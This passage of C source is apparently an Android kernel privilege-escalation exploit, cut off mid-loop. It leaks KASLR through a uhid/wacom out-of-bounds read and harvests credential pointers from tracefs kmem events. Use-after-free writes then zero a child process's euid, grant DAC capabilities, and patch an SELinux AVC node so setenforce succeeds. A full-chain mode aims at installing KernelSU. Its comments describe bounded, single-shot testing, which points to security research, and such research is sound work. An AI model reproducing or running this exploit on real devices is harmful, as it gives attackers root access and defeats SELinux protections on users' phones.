            if (n < 0) n = 0;
            snprintf(path, sizeof(path), "/data/local/tmp/kmem_probe_cpu%d.raw", c);
            if (write_all_bytes(path, raw, (size_t)n) != 0) {
                fprintf(stderr, "[-] kmem-probe: cannot write %s\n", path);
                rc = 1;
                goto stop_trace;
            }
            printf("[*] kmem-probe: cpu%d raw=%ld bytes\n", c, n);
        }
    }
    rc = 0;
stop_trace:
    trace_wr(TR_PATH "/tracing_on", "0");
cleanup:
    if (fd_p >= 0) { uhid_destroy(fd_p); close(fd_p); }
    if (fd_t >= 0) { close(fd_t); }
    if (spray_fd[0][0] >= 0) spray_release();
    trace_wr(TR_PATH "/events/kmem/rss_stat/trigger",
             "!enable_event:kmem:kmem_cache_alloc\n");
    trace_wr(TR_PATH "/events/kmem/rss_stat/trigger",
             "!enable_event:kmem:kmalloc\n");
    trace_wr(TR_PATH "/events/kmem/rss_stat/trigger",
             "!enable_event:kmem:kfree\n");
    trace_wr(TR_PATH "/events/kmem/rss_stat/trigger",
             "!enable_event:kmem:kmem_cache_free\n");
    trace_wr(TR_PATH "/tracing_on", "0");
    trace_reset();
    trace_wr(TR_PATH "/buffer_size_kb", "7\n");
    free(raw);
    free(payload);
    return rc;
}

/*
 * Safe pad-path functional probe: both synthetic devices stay alive, so the
 * real touch_input pointer is valid. Send pad TOUCHONOFF reports and read the
 * touch evdev node opened before the pad was created. Observing EV_SW /
 * SW_MUTE_DEVICE proves the report really reaches wacom_wac_pad_event() and
 * shared->touch_input is the node we think it is. No object is freed here.
 */
static int run_pad_path_probe(void) {
    char old[MAXEV][16], mid[MAXEV][16];
    int tfds[MAXEV], tcount = 0, rc = 1;
    int fd_t = -1, fd_p = -1;
    memset(tfds, -1, sizeof(tfds));
    int nold = list_events(old);
    fd_t = uhid_open();
    if (fd_t < 0) goto out;
    if (uhid_create(fd_t, NAME_TOUCH, PHYS_COMMON, 0x1101, rdesc_touch,
                    sizeof(rdesc_touch)) < 0) goto out;
    if (!pump_until_start(fd_t, now_ms() + 3000)) {
        fprintf(stderr, "[-] pad-path: touch device did not start\n");
        goto out;
    }
    usleep(100000);
    int nmid = list_events(mid);
    printf("[*] pad-path: events before=%d after-touch=%d\n", nold, nmid);
    for (int i = 0; i < nmid; i++) {
        int seen = 0;
        for (int j = 0; j < nold; j++)
            if (!strcmp(mid[i], old[j])) { seen = 1; break; }
        if (seen) continue;
        char path[64];
        snprintf(path, sizeof(path), "/dev/input/%s", mid[i]);
        int f = open(path, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
        printf("[*] pad-path: touch-side new node %s fd=%d\n", mid[i], f);
        if (f >= 0 && tcount < MAXEV) tfds[tcount++] = f;
    }
    if (!tcount) {
        fprintf(stderr, "[-] pad-path: no touch evdev nodes opened\n");
        goto out;
    }
    fd_p = uhid_open();
    if (fd_p < 0) goto out;
    if (uhid_create(fd_p, NAME_PAD, PHYS_COMMON, 0x1102, rdesc_pad,
                    sizeof(rdesc_pad)) < 0) goto out;
    if (!pump_until_start(fd_p, now_ms() + 3000)) {
        fprintf(stderr, "[-] pad-path: pad device did not start\n");
        goto out;
    }
    usleep(100000);
    /* Drain any open/initial events. */
    for (int i = 0; i < tcount; i++) {
        struct input_event ev;
        while (read(tfds[i], &ev, sizeof(ev)) == (ssize_t)sizeof(ev)) {}
    }
    const unsigned char reps[4][2] = {
        {0x02, 0x02}, {0x02, 0x00}, {0x02, 0x02}, {0x02, 0x00}
    };
    for (int r = 0; r < 4; r++) {
        int w = uhid_input_raw(fd_p, reps[r], 2);
        printf("[*] pad-path: sent pad report %d (id=0x02 data=0x%02x) write=%d\n",
               r + 1, reps[r][1], w);
        usleep(30000);
    }
    int sw_count = 0;
    for (int i = 0; i < tcount; i++) {
        int total = 0;
        struct input_event ev;
        ssize_t n;
        while ((n = read(tfds[i], &ev, sizeof(ev))) == (ssize_t)sizeof(ev)) {
            total++;
            if (ev.type == EV_SW && ev.code == SW_MUTE_DEVICE) {
                sw_count++;
                printf("[+] pad-path: EV_SW SW_MUTE_DEVICE value=%d\n", ev.value);
            }
        }
        printf("[*] pad-path: touch fd[%d] read %d events (last read=%zd errno=%d)\n",
               i, total, n, errno);
    }
    if (sw_count > 0) {
        printf("[+] pad-path PASS: pad TOUCHONOFF reached live shared->touch_input (%d SW events)\n", sw_count);
        rc = 0;
    } else {
        fprintf(stderr, "[-] pad-path FAIL: no EV_SW event observed on the touch-side node\n");
    }
out:
    for (int i = 0; i < tcount; i++) close(tfds[i]);
    if (fd_p >= 0) { uhid_destroy(fd_p); close(fd_p); }
    if (fd_t >= 0) { uhid_destroy(fd_t); close(fd_t); }
    return rc;
}

/*
 * Highest-risk, deliberately bounded checkpoint: after the same leak/trace
 * steps validated above, perform exactly ONE direct_uaf_write() attempt to a
 * traced child's cred+0x10, ask that child for geteuid(), then exit. It does
 * not modify capabilities, SELinux/AVC state, or load a kernel module.
 */
static int single_shot_uaf_test(int cpu, long spray_n, long spread_ms,
                                int root_probe_after, int grant_dac_after,
                                int align_permitted_after, int avc_probe_after,
                                int avc_grant_after) {
    unsigned char *raw = malloc(TRACE_BUF_BYTES);
    unsigned long long cand = 0;
    pid_t child = -1;
    int go = -1, st = -1;
    int hello_ok = 0;
    int result = 1;
    if (!raw) {
        fprintf(stderr, "[-] single-shot malloc failed\n");
        return 1;
    }
    if (trace_prepare() != 0) {
        fprintf(stderr, "[-] single-shot trace_prepare failed\n");
        free(raw);
        return 1;
    }
    if (spray_setup() < 0) {
        free(raw);
        return 1;
    }
    for (int i = 0; i < 32 && !cand; i++) {
        int g = -1, s = -1;
        pid_t c = spawn_wait_child(cpu, &g, &s);
        if (c < 0)
            break;
        trace_reset();
        trace_wr(TR_PATH "/tracing_on", "1");
        (void)!write(g, "A", 1);
        uint32_t h = 0;
        int hn = read_full(s, &h, sizeof(h));
        hello_ok = hn == 0 && h == CHILD_HELLO;
        trace_wr(TR_PATH "/tracing_on", "0");
        long n = trace_read_cpu(cpu, raw, TRACE_BUF_BYTES);
        if (n > 0) {
            (void)trace_cred_ptr(raw, (size_t)n, (int)c);
            printf("[*] single-shot trace try %d hello=%d bytes=%ld pidhits=%d reqhits=%d sitehits=%d cred_matches=%d pairs=%d\n",
                   i + 1, hello_ok, n, g_tr_pidhit, g_tr_reqhit, g_tr_sitehit,
                   g_tr_npts, g_npairs);
            if (hello_ok && g_tr_npts > 0 && g_npairs > 0 &&
                g_pair_cred[0] == g_tr_ptrs[0] &&
                (g_tr_ptrs[0] >> 48) == 0xffff) {
                cand = g_tr_ptrs[0];
                child = c;
                go = g;
                st = s;
                printf("[*] single-shot target cred = %#llx (cred/blob/+both lists agree)\n", cand);
                break;
            }
            if (hello_ok && g_tr_npts > 0)
                printf("[*] single-shot trace not unambiguous: pair0=%#llx cred0=%#llx; discarding this child\n",
                       g_npairs > 0 ? g_pair_cred[0] : 0ULL, g_tr_ptrs[0]);
        } else {
            printf("[*] single-shot trace try %d hello=%d bytes=%ld (no trace data)\n",
                   i + 1, hello_ok, n);
        }
        (void)!write(g, "Q", 1);
        close(g);
        close(s);
        int ws = 0;
        waitpid(c, &ws, 0);
    }
    /* Turn traces back off before the only UAF attempt. */
    trace_wr(TR_PATH "/tracing_on", "0");
    trace_wr(TR_PATH "/events/kmem/rss_stat/trigger",
             "!enable_event:kmem:kmem_cache_alloc\n");
    trace_wr(TR_PATH "/events/kmem/rss_stat/trigger",
             "!enable_event:kmem:kmalloc\n");
    trace_reset();
    trace_wr(TR_PATH "/buffer_size_kb", "7\n");
    free(raw);
    raw = NULL;
    if (!cand) {
        fprintf(stderr, "[-] single-shot: no unambiguous trace candidate; no UAF write attempted\n");
        spray_release();
        return 1;
    }
    uint32_t before = 0xffffffffu;
    if (write(go, "E", 1) != 1 || read_full(st, &before, sizeof(before)) != 0) {
        fprintf(stderr, "[-] single-shot baseline oracle failed; no UAF write attempted\n");
        (void)!write(go, "Q", 1);
        close(go); close(st); waitpid(child, NULL, 0);
        spray_release();
        return 1;
    }
    printf("[*] single-shot baseline euid=%u; about to make ONE direct_uaf_write attempt to cred+0x10\n",
           before);
    if (before == 0) {
        fprintf(stderr, "[-] single-shot baseline euid already zero; refusing ambiguous test\n");
        (void)!write(go, "Q", 1);
        close(go); close(st); waitpid(child, NULL, 0);
        spray_release();
        return 1;
    }
    int rc = direct_uaf_write(cand + 0x10, spray_n, spread_ms);
    spray_drain();
    printf("[*] single-shot direct_uaf_write returned %d\n", rc);
    uint32_t after = 0xffffffffu;
    int read_ok = 0;
    if (write(go, "E", 1) == 1 && read_full(st, &after, sizeof(after)) == 0)
        read_ok = 1;
    printf("[*] single-shot post-write oracle euid=%s%u\n", read_ok ? "" : "(read failed) ", after);
    if (read_ok && before != 0 && after == 0) {
        printf("[+] SINGLE_SHOT_SUCCESS: child euid 0 after exactly one UAF write\n");
        result = 0;
        if (grant_dac_after) {
            /* One additional store only. The EV_SW word at cred+0x36 lands
             * as effective caps 0x0e = DAC_OVERRIDE|DAC_READ_SEARCH|FOWNER,
             * and its leading bytes are the unused high half of cap_permitted.
             * No SYS_MODULE/MAC_ADMIN and no bounding-set overwrite. The
             * child has not allocated a new cred since the euid write, so R
             * is still its live credential for this second and final fire. */
            uint64_t caps[2] = { 0, 0 };
            int rc2 = direct_uaf_write(cand + 0x36, spray_n, spread_ms);
            spray_drain();
            printf("[*] cap-increment: direct_uaf_write(cred+0x36) returned %d\n", rc2);
            if (rc2 < 0 || write(go, "C", 1) != 1 ||
                read_full(st, caps, sizeof(caps)) != 0) {
                fprintf(stderr, "[-] cap-increment: could not read capability sets\n");
                result = 1;
            } else {
                printf("[*] cap-increment: CapEff=%#llx CapBnd=%#llx\n",
                       (unsigned long long)caps[0],
                       (unsigned long long)caps[1]);
                if ((caps[0] & 0x0eULL) == 0x0eULL)
                    printf("[+] CAP_DAC_INCREMENT_SUCCESS: effective DAC_OVERRIDE|DAC_READ_SEARCH|FOWNER bits present\n");
                else {
                    fprintf(stderr, "[-] CAP_DAC_INCREMENT_FAILED: expected effective bits 0xe\n");
                    result = 1;
                }
            }
            if (align_permitted_after) {
                /* Align valid permitted bits with effective bits. The fixed
                 * word at cred+0x2e writes its last two bytes into the
                 * invalid >63 reserved portion of cap_inheritable and its
                 * 0x0e byte into cap_permitted bits 1..3. It does not touch
                 * CapEff. High reserved bits 48/50 already present in Prm
                 * are harmless because they exceed CAP_LAST_CAP. */
                uint64_t check[2] = { 0, 0 };
                int rc3 = direct_uaf_write(cand + 0x2e, spray_n, spread_ms);
                spray_drain();
                printf("[*] cap-align: direct_uaf_write(cred+0x2e) returned %d\n", rc3);
                if (rc3 < 0 || write(go, "C", 1) != 1 ||
                    read_full(st, check, sizeof(check)) != 0) {
                    fprintf(stderr, "[-] cap-align: could not read capability sets\n");
                    result = 1;
                } else {
                    printf("[*] cap-align: CapEff=%#llx CapBnd=%#llx (after permitted store)\n",
                           (unsigned long long)check[0],
                           (unsigned long long)check[1]);
                    if ((check[0] & 0x0eULL) != 0x0eULL) {
                        fprintf(stderr, "[-] cap-align: effective DAC bits changed unexpectedly\n");
                        result = 1;
                    }
                }
            }
        }
        if (root_probe_after) {
            struct root_probe_result pr;
            memset(&pr, 0, sizeof(pr));
            if (write(go, "U", 1) == 1 && read_full(st, &pr, sizeof(pr)) == 0) {
                printf("[*] root-probe: setresuid(0,0,0) rc=%d errno=%u\n",
                       (int)pr.rc, pr.err);
                printf("[*] root-probe: uid=%u euid=%u suid=%u fsuid=%u\n",
                       pr.uid, pr.euid, pr.suid, pr.fsuid);
                printf("[*] root-probe: gid=%u egid=%u sgid=%u fsgid=%u\n",
                       pr.gid, pr.egid, pr.sgid, pr.fsgid);
                printf("[*] root-probe: CapInh=%#llx CapPrm=%#llx CapEff=%#llx\n",
                       (unsigned long long)pr.cap_inh,
                       (unsigned long long)pr.cap_prm,
                       (unsigned long long)pr.cap_eff);
                printf("[*] root-probe: CapBnd=%#llx CapAmb=%#llx selinux_enforce=%u\n",
                       (unsigned long long)pr.cap_bnd,
                       (unsigned long long)pr.cap_amb, pr.enforce);
                if (align_permitted_after) {
                    unsigned long long valid = 0x1ffffffffffULL; /* CAP_LAST_CAP=40 */
                    unsigned long long pvalid = (unsigned long long)pr.cap_prm & valid;
                    unsigned long long evalid = (unsigned long long)pr.cap_eff & valid;
                    printf("[*] cap-align: valid CapPrm=%#llx valid CapEff=%#llx (eff subset prm=%s)\n",
                           pvalid, evalid, (evalid & ~pvalid) == 0 ? "yes" : "NO");
                    if ((pvalid & 0x0eULL) == 0x0eULL &&
                        (evalid & 0x0eULL) == 0x0eULL &&
                        (evalid & ~pvalid) == 0)
                        printf("[+] CAP_ALIGN_SUCCESS: valid permitted/effective DAC bits match\n");
                    else {
                        fprintf(stderr, "[-] CAP_ALIGN_FAILED: valid effective bits are not covered by permitted\n");
                        result = 1;
                    }
                    struct cap_read_probe_result rr;
                    memset(&rr, 0, sizeof(rr));
                    if (write(go, "T", 1) == 1 &&
                        read_full(st, &rr, sizeof(rr)) == 0) {
                        printf("[*] cap-test: open(/data/system/packages.xml,O_RDONLY)=%s errno=%d; one-byte-read=%s errno=%d\n",
                               rr.open_ok ? "OK" : "DENIED", rr.open_err,
                               rr.read_ok ? "OK" : "DENIED", rr.read_err);
                        printf("[*] cap-test: only status/errno reported; no file contents were read into logs or sent over ADB\n");
                        if (rr.open_ok && rr.read_ok)
                            printf("[+] CAP_TEST_READ_OK: effective DAC capability passed both DAC and SELinux checks\n");
                        else
                            printf("[*] cap-test: read not permitted; CapEff bits remain present, so this is an SELinux/capability-policy boundary, not absence of the DAC bits\n");
                    } else {
                        fprintf(stderr, "[-] cap-test: no credential report returned\n");
                    }
                }
                if (pr.rc == 0 && pr.uid == 0 && pr.euid == 0 && pr.suid == 0)
                    printf("[+] ROOT_PROBE_SUCCESS: temporary child reports uid=euid=suid=0\n");
                else
                    fprintf(stderr, "[-] ROOT_PROBE_FAILED: setresuid did not yield uid=euid=suid=0\n");
                if (pr.rc != 0 || pr.uid != 0 || pr.euid != 0 || pr.suid != 0)
                    result = 1;
            } else {
                fprintf(stderr, "[-] root-probe: could not read child credential report\n");
                result = 1;
            }
            if (avc_probe_after) {
                struct avc_probe_result ar;
                int avc_observed_denied = 0;
                memset(&ar, 0, sizeof(ar));
                /* Re-arm only the kmem allocation trace for the denied
                 * setenforce attempt. No UAF write is issued in this block. */
                if (trace_prepare() != 0) {
                    fprintf(stderr, "[-] avc-probe: could not arm kmem trace\n");
                    result = 1;
                } else if (write(go, "A", 1) != 1 ||
                           read_full(st, &ar, sizeof(ar)) != 0) {
                    fprintf(stderr, "[-] avc-probe: no child observation returned\n");
                    result = 1;
                } else {
                    printf("[*] avc-probe: fsuid=%d open_ok=%d open_errno=%d write_ret=%lld write_errno=%d\n",
                           ar.fsuid, ar.open_ok, ar.open_err,
                           (long long)ar.write_ret, ar.write_err);
                    printf("[*] avc-probe: enforce_before=%d enforce_after=%d restore_attempted=%d restore_ret=%d restore_errno=%d\n",
                           ar.enforce_before, ar.enforce_after, ar.restore_attempted,
                           ar.restore_ret, ar.restore_err);
                    printf("[*] avc-probe: candidate avc_node=%#llx (observed only; NOT patched)\n",
                           (unsigned long long)ar.node);
                    printf("[*] avc-probe: write-only first trace hits=%d; second denied attempt hits=%d (write2_ret=%d errno=%d second_node=%#llx)\n",
                           ar.hits_first, ar.hits_second, ar.write2_ret,
                           ar.write2_err, (unsigned long long)ar.node_second);
                    for (int q = 0; q < ar.hits_first && q < 8; q++)
                        printf("[*] avc-probe: first-write candidate[%d]=%#llx\n",
                               q, (unsigned long long)ar.candidates[q]);
                    if (ar.open_ok && ar.write_ret < 0 && ar.node &&
                        (ar.node >> 48) == 0xffff && ar.enforce_after == 1) {
                        printf("[+] AVC_PROBE_DENIED_NODE_FOUND: would-be setenforce denied with errno=%d; candidate node canonical; no flags changed\n",
                               ar.write_err);
                        avc_observed_denied = 1;
                    } else if (ar.restore_attempted && ar.enforce_after == 1) {
                        printf("[!] AVC_PROBE_UNEXPECTEDLY_ALLOWED: write succeeded and enforcing was restored to1; no node patch made\n");
                    } else if (ar.restore_attempted) {
                        fprintf(stderr, "[-] avc-probe: write unexpectedly succeeded and restore status unclear (enforce_after=%d)\n",
                                ar.enforce_after);
                        result = 1;
                    } else {
                        fprintf(stderr, "[-] avc-probe: did not obtain a canonical node from a denied write (open=%d errno=%d write_ret=%lld errno=%d node=%#llx)\n",
                                ar.open_ok, ar.open_err, (long long)ar.write_ret,
                                ar.write_err, (unsigned long long)ar.node);
                        result = 1;
                    }
                }
                /* Restore the tracefs baseline after the observation. */
                trace_wr(TR_PATH "/tracing_on", "0");
                trace_wr(TR_PATH "/events/kmem/rss_stat/trigger",
                         "!enable_event:kmem:kmem_cache_alloc\n");
                trace_wr(TR_PATH "/events/kmem/rss_stat/trigger",
                         "!enable_event:kmem:kmalloc\n");
                trace_reset();
                trace_wr(TR_PATH "/buffer_size_kb", "7\n");
                if (avc_grant_after && avc_observed_denied) {
                    struct avc_grant_result gr;
                    memset(&gr, 0, sizeof(gr));
                    printf("[*] avc-grant: ONE UAF write to observed node+0x1c (%#llx); no retry\n",
                           (unsigned long long)(ar.node + 28));
                    int rc4 = direct_uaf_write(ar.node + 28, spray_n, spread_ms);
                    spray_drain();
                    printf("[*] avc-grant: direct_uaf_write(node+0x1c) returned %d\n", rc4);
                    if (rc4 < 0 || write(go, "G", 1) != 1 ||
                        read_full(st, &gr, sizeof(gr)) != 0) {
                        fprintf(stderr, "[-] avc-grant: no post-write observation returned\n");
                        result = 1;
                    } else {
                        printf("[*] avc-grant: open=%d errno=%d write0_ret=%lld write0_errno=%d enforce_mid=%d\n",
                               gr.open_ok, gr.open_err, (long long)gr.write0_ret,
                               gr.write0_err, gr.enforce_mid);
                        printf("[*] avc-grant: restore_attempted=%d restore_ret=%lld restore_errno=%d enforce_final=%d\n",
                               gr.restore_attempted, (long long)gr.restore_ret,
                               gr.restore_err, gr.enforce_final);
                        if (gr.write0_ret == 1 && gr.enforce_mid == 0 &&
                            gr.restore_attempted && gr.restore_ret == 1 &&
                            gr.enforce_final == 1) {
                            printf("[+] AVC_GRANT_SUCCESS: only the observed cached decision permitted setenforce; write0 succeeded and Enforcing immediately restored to1\n");
                        } else if (gr.write0_ret < 0 && gr.enforce_final == 1) {
                            fprintf(stderr, "[-] avc-grant: setenforce still denied errno=%d; single flags write missed, NOT retrying\n",
                                    gr.write0_err);
                            result = 1;
                        } else {
                            fprintf(stderr, "[-] avc-grant: unexpected state write0_ret=%lld enforce_mid=%d restore_attempted=%d restore_ret=%lld restore_errno=%d enforce_final=%d\n",
                                    (long long)gr.write0_ret, gr.enforce_mid,
                                    gr.restore_attempted, (long long)gr.restore_ret,
                                    gr.restore_err, gr.enforce_final);
                            result = 1;
                        }
                    }
                }
            }
        }
    } else {
        fprintf(stderr, "[-] single-shot did not change child euid; NOT retrying\n");
    }
    (void)!write(go, "Q", 1);
    close(go);
    close(st);
    int ws = 0;
    waitpid(child, &ws, 0);
    spray_release();
    return result;
}

static void usage(const char *p) {
    fprintf(stderr,
        "usage: %s [--spray N] [--spread MS] [--cpu N] [--syms PATH] MODE\n"
        "  Modes: --leak-only | --trace-only | --single-shot | --root-probe |\n"
        "         --grant-dac | --grant-dac-clean | --avc-probe | --avc-grant | --kmem-probe | --pad-path\n"
        "  --full-chain is now REQUIRED explicitly to run the legacy chain\n"
        "  (credential probes, AVC/setenforce, KernelSU). It is not our 5.4 endgame.\n"
        "  --spread takes exactly one value, milliseconds. Numeric options are strict.\n",
        p);
}

int main(int argc, char **argv) {
    if (argc > 1 && !strcmp(argv[1], "wait"))
        return wait_child_main();

    setvbuf(stdout, NULL, _IONBF, 0);

    long spray_n = 4096, spread_ms = 300;
    int cpu = 0;
    int leak_only = 0;
    int trace_only = 0;
    int single_shot = 0;
    int kmem_probe = 0;
    int pad_path = 0;
    int root_probe = 0;
    int grant_dac = 0;
    int align_permitted = 0;
    int avc_probe = 0;
    int avc_grant = 0;
    int full_chain = 0;
    const char *syms = "/data/local/tmp/ko-syms-5.15.178.txt";

    for (int i = 1; i < argc; i++) {
        if (!strcmp(argv[i], "--spray") && i + 1 < argc) {
            char *endp = NULL;
            long v = strtol(argv[++i], &endp, 10);
            if (!endp || *endp || v < 1 || v > 1000000) {
                fprintf(stderr, "[-] invalid --spray value (expected integer 1..1000000)\n");
                return 2;
            }
            spray_n = v;
        }
        else if (!strcmp(argv[i], "--spread") && i + 1 < argc) {
            char *endp = NULL;
            long v = strtol(argv[++i], &endp, 10);
            if (!endp || *endp || v < 0 || v > 600000) {
                fprintf(stderr, "[-] invalid --spread value (expected milliseconds 0..600000)\n");
                return 2;
            }
            spread_ms = v;
        } else if (!strcmp(argv[i], "--cpu") && i + 1 < argc)
            cpu = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--syms") && i + 1 < argc)
            syms = argv[++i];
        else if (!strcmp(argv[i], "--leak-only"))
            leak_only = 1;
        else if (!strcmp(argv[i], "--trace-only"))
            trace_only = 1;
        else if (!strcmp(argv[i], "--single-shot"))
            single_shot = 1;
        else if (!strcmp(argv[i], "--kmem-probe"))
            kmem_probe = 1;
        else if (!strcmp(argv[i], "--pad-path"))
            pad_path = 1;
        else if (!strcmp(argv[i], "--root-probe"))
            root_probe = 1;
        else if (!strcmp(argv[i], "--grant-dac"))
            grant_dac = 1;
        else if (!strcmp(argv[i], "--grant-dac-clean")) {
            grant_dac = 1;
            align_permitted = 1;
        }
        else if (!strcmp(argv[i], "--avc-probe")) {
            grant_dac = 1;
            align_permitted = 1;
            root_probe = 1;
            avc_probe = 1;
        }
        else if (!strcmp(argv[i], "--avc-grant")) {
            grant_dac = 1;
            align_permitted = 1;
            root_probe = 1;
            avc_probe = 1;
            avc_grant = 1;
        }
        else if (!strcmp(argv[i], "--full-chain"))
            full_chain = 1;
        else {
            usage(argv[0]);
            return 2;
        }
    }

    printf("[*] spray=%ld spread=%ldms\n", spray_n, spread_ms);
    int capped_mode = leak_only || trace_only || single_shot || kmem_probe ||
                      pad_path || root_probe || grant_dac;
    if (full_chain && capped_mode) {
        fprintf(stderr, "[-] --full-chain cannot be combined with a bounded mode; refusing\n");
        return 2;
    }
    if (!full_chain && !capped_mode) {
        fprintf(stderr, "[-] no mode selected; refusing to default to the full chain\n");
        usage(argv[0]);
        return 2;
    }

    /* --leak-only stops after the KASLR read, before creating or removing
     * any coordination/proof files. */
    if (full_chain) {
      /* Coordination/proof files are recreated per run; a stale go.flag
       * would let the child leave its wait loop early. */
      unlink("/data/local/tmp/go.flag");
      unlink("/data/local/tmp/ksu.cfg");
      unlink("/data/local/tmp/cve99491.out");
      unlink("/data/local/tmp/cve99491.exec.out");
      unlink("/data/local/tmp/cve99491.sh.out");
      unlink("/data/local/tmp/cve99491.ksu.out");
      /* The final stage runs with fsuid 0 after the credential patch and
       * cannot create files in this 0771 directory (other has x only).
       * Pre-create the proof files world-writable so its opens keep
       * working past the fsuid change. */
      {
        static const char *logs[] = {
            "/data/local/tmp/cve99491.out",
            "/data/local/tmp/cve99491.exec.out",
            "/data/local/tmp/cve99491.sh.out",
            "/data/local/tmp/cve99491.ksu.out",
        };

        for (unsigned i = 0; i < sizeof(logs) / sizeof(logs[0]); i++) {
            int lf = open(logs[i], O_CREAT | O_WRONLY, 0666);

            if (lf >= 0) {
                fchmod(lf, 0666);
                close(lf);
            }
        }
      }
    }

    {
        cpu_set_t set;

        /* Preserve the pre-pin online/allowed mask for the all-CPU skb sweep. */
        if (sched_getaffinity(0, sizeof(g_spray_mask), &g_spray_mask) == 0)
            g_spray_mask_valid = 1;
        CPU_ZERO(&set);
        CPU_SET(cpu, &set);
        if (sched_setaffinity(0, sizeof(set), &set) != 0) {
            perror("sched_setaffinity");
            return 1;
        }
    }
    if (pad_path)
        return run_pad_path_probe();
    if (kmem_probe)
        return run_kmem_probe(cpu, spray_n, spread_ms);

    /* 1. KASLR: worker.func low/high through the wacom OOB read. */
    unsigned lo = 0, hi = 0;
    int leak_ok = 0;

    for (int a = 0; a < 4 && !leak_ok; a++) {
        if (a)
            usleep(200000);
        /* 5.4 uhid_device: input2.data @ +0x46, leaked dword base +0x48,
         * worker.func @ +0x23f8 -> indices 2284/2285. */
        if (leak_word(2284, &lo) == 0 && leak_word(2285, &hi) == 0)
            leak_ok = 1;
    }
    if (!leak_ok) {
        fprintf(stderr, "[-] KASLR leak failed\n");
        return 1;
    }
    unsigned long long worker = ((unsigned long long)hi << 32) | lo;
    unsigned long long slide = worker - SYM_UHID_WORKER;

    printf("[+] worker.func = %#llx  slide = %#llx\n", worker, slide);
    if ((slide & 0x1fffffULL) != 0) {
        fprintf(stderr,
                "[-] leaked pointer does not yield a 2 MiB-aligned slide; "
                "check the 5.4 leak indices\n");
        return 1;
    }
    if (leak_only)
        return 0;
    if (trace_only)
        return trace_only_credential_check(cpu);
    if (single_shot || root_probe || grant_dac)
        return single_shot_uaf_test(cpu, spray_n, spread_ms,
                                    root_probe || grant_dac, grant_dac,
                                    align_permitted, avc_probe, avc_grant);

    /* 2. Trace window: the world-writable kmem/rss_stat trigger enables
     *    kmem_cache_alloc/kmalloc for the shell; the child's exec then
     *    exposes its committed cred and SELinux blob in the raw ring. */
    if (trace_prepare() != 0) {
        fprintf(stderr, "[-] trace prepare failed\n");
        return 1;
    }
    if (spray_setup() < 0)
        return 1;

    unsigned char *raw = malloc(TRACE_BUF_BYTES);

    if (!raw) {
        fprintf(stderr, "[-] trace buffer alloc failed\n");
        return 1;
    }

    /* 3. Spawn the wait child and capture its exec cred.  The first
     *    allocation of the window is the committed exec cred; a window
     *    with fewer than two cred/blob pairs never contained it. */
    unsigned long long R = 0;
    pid_t child = -1;
    int go = -1, st = -1;

    for (int i = 0; i < 96 && !R; i++) {
        int g = -1, s = -1;
        int hello_ok = 0;
        pid_t c = spawn_wait_child(cpu, &g, &s);

        if (c < 0)
            break;
        trace_reset();
        trace_wr(TR_PATH "/tracing_on", "1");
        (void)!write(g, "A", 1);
        /* The child writes CHILD_HELLO after execve completes, i.e. after
         * prepare_creds allocated and commit_creds installed the live
         * cred.  Waiting for it instead of a fixed sleep puts that
         * allocation in every trace window even under load. */
        {
            uint32_t h = 0;
            int hn = read_full(s, &h, sizeof(h));

            hello_ok = hn == 0 && h == CHILD_HELLO;
            if (!hello_ok)
                printf("[-] child %d exec handshake failed (n=%d)\n",
                       (int)c, hn);
        }
        trace_wr(TR_PATH "/tracing_on", "0");
        long n = trace_read_cpu(cpu, raw, TRACE_BUF_BYTES);

        if (n > 0) {
            (void)trace_cred_ptr(raw, n, (int)c);
            printf("[*] trace pairs=%d\n", g_npairs);
            /* On 5.15 the SELinux blob pairing was required as an extra
             * confidence signal.  The 5.4 inlined lsm_cred_alloc uses a
             * different kzalloc callsite, so fall back to the cred-only
             * matches when no blob pair was observed; all such pointers are
             * still tried against the child's geteuid() oracle below. */
            if (hello_ok && (g_npairs >= 2 || g_tr_npts > 0)) {
                R = g_npairs >= 2 ? g_pair_cred[0] : g_tr_ptrs[0];
                child = c;
                go = g;
                st = s;
            }
        }
    }
    free(raw);
    if (!R) {
        fprintf(stderr, "[-] no reachable child cred\n");
        return 1;
    }
    printf("[+] child %d cred = %#llx (direct vals path)\n", (int)child, R);

    /* 4. Locate the live cred with a userspace oracle: a direct vals
     *    store at cred+0x10 leaves sgid = 0x000e0005 and euid = 0,
     *    which the child reports through the status pipe. */
    unsigned long long cand[12], live = 0;
    int nc = 0;

    for (int k = 0; k < g_npairs && nc < 12; k++)
        cand[nc++] = g_pair_cred[k];
    for (int k = 0; k < g_tr_npts && nc < 12; k++) {
        int dup = 0;

        for (int j = 0; j < nc; j++)
            if (cand[j] == g_tr_ptrs[k])
                dup = 1;
        if (!dup)
            cand[nc++] = g_tr_ptrs[k];
    }
    if (!nc)
        cand[nc++] = R;
    printf("[*] probing %d cred candidates (first=%#llx)\n", nc, cand[0]);
    for (int k = 0; k < nc; k++)
        printf("[*] cand[%d]=%#llx\n", k, cand[k]);
    for (int k = 0; k < nc && !live; k++) {
        /* The exec cred is the first allocation in the window; give it
         * more attempts than the aliases. */
        int tries = k == 0 ? 4 : 2;

        for (int t = 0; t < tries && !live; t++) {
            uint32_t eu = 0xffffffffu;

            if (direct_uaf_write(cand[k] + 0x10, spray_n, spread_ms) < 0)
                continue;
            spray_drain();
            if (write(go, "E", 1) != 1)
                break;
            if (read_full(st, &eu, sizeof(eu)) != 0)
                break;
            printf("[*] cand %d/%d try %d euid=%u\n", k + 1, nc, t + 1, eu);
            if (eu == 0)
                live = cand[k];
        }
    }
    if (!live) {
        fprintf(stderr, "[-] no live cred among %d candidates\n", nc);
        return 1;
    }
    R = live;
    printf("[+] live cred %#llx via euid oracle\n", R);

    /* 5. Capabilities: two overlapping stores pin the bits finit_module
     *    (CAP_SYS_MODULE), the enforce write (CAP_MAC_ADMIN) and the
     *    /data/adb opens (CAP_DAC_OVERRIDE) need; a third store keeps
     *    them in cap_bset for exec'd ksud children.  Each store is an
     *    independent UAF fire, so the loop reads eff/bnd back from the
     *    child's /proc/self/status and re-fires only the missing parts.
     *    W3 runs last: its code word is what leaves cap_bset = 0xe. */
    uint64_t caps[2] = { 0, 0 };
    int caps_ok = 0;

    for (int round = 0; round < 8 && !caps_ok; round++) {
        int fired_w2 = 0;

        if ((caps[0] & 0x000000000000000eULL) != 0x000000000000000eULL) {
            (void)direct_uaf_write(R + 0x36, spray_n, spread_ms);
            spray_drain();
        }
        if ((caps[0] & 0x0000000e00050000ULL) != 0x0000000e00050000ULL) {
            (void)direct_uaf_write(R + 0x3a, spray_n, spread_ms);
            spray_drain();
            fired_w2 = 1;
        }
